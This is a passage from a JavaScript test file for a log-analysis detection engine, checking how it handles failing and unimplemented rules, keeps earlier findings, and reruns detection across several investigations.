      VALUES (?, ?, 'Synthetic rule used by tests.', 'high', 85, 1, '{}', '{}', '[]', NULL, 'Test', 1, ?)
    `);
    insertRule.run('custom-fragile', 'Custom fragile rule', ts);
    insertRule.run('ghost-rule', 'Rule without implementation', ts);

    let shouldThrow = false;
    const customRule = {
      id: 'custom-fragile',
      run({ events }) {
        if (shouldThrow) throw new Error('simulated rule failure');
        return [{
          rule_id: 'custom-fragile', severity: 'high', confidence: 90, priority_score: 72, priority_label: 'P1 – Critical',
          title: 'Custom finding', explanation: 'Custom explanation text.', evidence_summary: 'Custom evidence summary.',
          events: [events[0]],
        }];
      },
    };
    RULE_MAP.set('custom-fragile', customRule);
    try {
      const first = runDetection(ctx.db, ctx.inv.id, { config: ctx.config });
      assert.equal(first.errors.length, 1, 'only the unimplemented rule errors');
      assert.deepEqual(first.errors[0], { rule_id: 'ghost-rule', message: 'No implementation found for configured rule.' });
      assert.equal(first.results.find((r) => r.rule_id === 'ghost-rule').error, true);
      assert.equal(first.findings, 3, 'two built-in findings + custom finding');
      const customRow = ctx.db.prepare("SELECT * FROM detections WHERE investigation_id = ? AND rule_id = 'custom-fragile'").get(ctx.inv.id);
      assert.ok(customRow);
      assert.equal(customRow.title, 'Custom finding');
      assert.equal(customRow.explanation, 'Custom explanation text.');
      assert.equal(customRow.evidence_summary, 'Custom evidence summary.');
      assert.equal(customRow.confidence, 90);
      assert.equal(customRow.event_count, 1);

      // Now make the custom rule throw: its prior finding is preserved and other rules still run.
      shouldThrow = true;
      const second = runDetection(ctx.db, ctx.inv.id, { config: ctx.config });
      assert.equal(second.findings, 2);
      assert.equal(second.created, 0);
      assert.equal(second.removed, 0, 'failed rule keeps its previous finding');
      assert.equal(second.errors.length, 2);
      const fragileError = second.errors.find((e) => e.rule_id === 'custom-fragile');
      assert.ok(fragileError);
      assert.match(fragileError.message, /simulated rule failure/);
      const result = second.results.find((r) => r.rule_id === 'custom-fragile');
      assert.deepEqual(result, { rule_id: 'custom-fragile', enabled: true, findings: 0, error: true });
      assert.ok(ctx.db.prepare('SELECT id FROM detections WHERE id = ?').get(customRow.id), 'previous detection row still exists');
      assert.equal(ctx.db.prepare("SELECT COUNT(*) AS n FROM detections WHERE investigation_id = ? AND rule_id = 'auth-bruteforce'").get(ctx.inv.id).n, 1);

      // Recover the rule: the original finding is matched by signature and updated rather than duplicated.
      shouldThrow = false;
      const third = runDetection(ctx.db, ctx.inv.id, { config: ctx.config });
      assert.equal(third.created, 0);
      assert.equal(third.updated, 3);
      assert.equal(third.errors.length, 1);
      assert.equal(ctx.db.prepare("SELECT COUNT(*) AS n FROM detections WHERE investigation_id = ? AND rule_id = 'custom-fragile'").get(ctx.inv.id).n, 1);
      assert.ok(ctx.db.prepare('SELECT id FROM detections WHERE id = ?').get(customRow.id));
    } finally {
      RULE_MAP.delete('custom-fragile');
    }
  } finally {
    ctx.cleanup();
  }
});

test('engine handles missing investigations and batch reruns across investigations', async () => {
  const ctx = await makeContext();
  try {
    assert.equal(runDetection(ctx.db, 'inv_missing'), null);
    assert.equal(runInvestigationAnalysis(ctx.db, 'inv_missing'), null);
    const second = addInvestigation(ctx, 'Second');
    assert.equal(second.id === ctx.inv.id, false);
    const lines = engineLogLines().join('\n');
    await ingestText(ctx, 'auth.log', `${lines}\n`, { nowMs: REF_NOW });
    await ingestText(ctx, 'auth2.log', `${lines}\n`, { nowMs: REF_NOW, investigationId: second.id });
    // runAllInvestigations reruns every investigation and returns one result per investigation.
    const results = runAllInvestigations(ctx.db, { config: ctx.config });
    assert.equal(results.length, 2);
    for (const r of results) {
      assert.equal(r.detection.findings, 2);
      assert.equal(r.detection.created, 0);
      assert.equal(r.detection.updated, 2);
      assert.equal(r.detection.events_considered, 7);
    }
    assert.equal(ctx.db.prepare('SELECT COUNT(*) AS n FROM detections').get().n, 4);
  } finally {
    ctx.cleanup();
  }
});
